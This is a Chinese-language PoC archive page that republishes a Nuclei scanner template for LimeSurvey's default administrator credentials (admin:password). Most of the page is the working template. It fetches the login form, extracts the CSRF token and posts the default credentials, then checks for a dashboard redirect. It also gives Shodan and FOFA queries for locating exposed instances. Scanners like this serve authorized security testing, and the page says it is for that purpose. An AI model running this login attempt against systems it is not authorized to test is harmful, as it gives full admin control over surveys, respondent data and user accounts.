---
title: 'limesurvey-default-login: LimeSurvey - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: limesurvey
product: LimeSurvey
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/limesurvey-default-login.yaml
biupoc_url: https://poc.biu.life/ti/rQOOTQu5RTjdeUon1c7NkYAoRm8jDKAqViCKp-WxcIR1SNBUnLP_WdKEYpMc0D_tD0RTo929gRLNwhQe2WpKcd4E-jQPYRSGW7S3DND_Lw
references:
- https://pentest-tools.com/vulnerabilities-exploits/limesurvey-default-admin-credentials_29060
- https://forums.limesurvey.org/forum/installation-a-update-issues/119315-how-to-login-to-admin-with-a-unconfigured-system
- https://github.com/LimeSurvey/LimeSurvey/blob/master/application/config/config-defaults.php
- https://www.limesurvey.org/manual/First_login_-_your_user_preferences
- https://survey-consulting.com/how-to-restore-a-limesurvey-password/
- https://forums.limesurvey.org/forum/installation-a-update-issues/97899-admin-password
---

# limesurvey-default-login: LimeSurvey - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rQOOTQu5RTjdeUon1c7NkYAoRm8jDKAqViCKp-WxcIR1SNBUnLP_WdKEYpMc0D_tD0RTo929gRLNwhQe2WpKcd4E-jQPYRSGW7S3DND_Lw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LimeSurvey
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected the LimeSurvey survey management platform was found to be using default administrator credentials (admin:password). An attacker was able to gain full administrative access to manage surveys, responses, and user accounts.

## PoC

```yaml
id: limesurvey-default-login

info:
  name: LimeSurvey - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected the LimeSurvey survey management platform was found to be using default administrator credentials (admin:password). An attacker was able to gain full administrative access to manage surveys, responses, and user accounts.
  reference:
    - https://github.com/LimeSurvey/LimeSurvey/blob/master/application/config/config-defaults.php
    - https://www.limesurvey.org/manual/Optional_settings
  metadata:
    verified: true
    max-request: 2
    vendor: limesurvey
    product: limesurvey
    shodan-query: 'http.title:"LimeSurvey"'
    fofa-query: 'title="LimeSurvey"'
  tags: limesurvey,default-login,auth

variables:
  username: "admin"
  password: "password"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /index.php/admin/authentication/sa/login HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "LimeSurvey", "loginform")'
        condition: and

    extractors:
      - type: regex
        name: csrf_token
        part: header
        group: 1
        internal: true
        regex:
          - 'YII_CSRF_TOKEN=([^;]+)'

  - raw:
      - |
        POST /index.php/admin/authentication/sa/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: YII_CSRF_TOKEN={{csrf_token}}

        user={{username}}&password={{password}}&YII_CSRF_TOKEN={{csrf_token}}&login_submit=login

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - 'contains_any(to_lower(header), "adminsidepanel", "dashboard", "admin/index")'
        condition: and
# digest: 4a0a0047304502201b747bc58acafb08cfef92ba76ccd7e9e4c7a38a26252056bd2ac8131c9f53a102210092799695e4103a6f9b25b1618c7ce94f63249e78f2e98a108a65db04d78630eb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_limesurvey-default-login-limesurvey-default-admin-credentials.yaml`](../../pocs/2026/2026_limesurvey-default-login-limesurvey-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/limesurvey-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/limesurvey-default-admin-credentials_29060
- https://forums.limesurvey.org/forum/installation-a-update-issues/119315-how-to-login-to-admin-with-a-unconfigured-system
- https://github.com/LimeSurvey/LimeSurvey/blob/master/application/config/config-defaults.php
- https://www.limesurvey.org/manual/First_login_-_your_user_preferences
- https://survey-consulting.com/how-to-restore-a-limesurvey-password/
- https://forums.limesurvey.org/forum/installation-a-update-issues/97899-admin-password
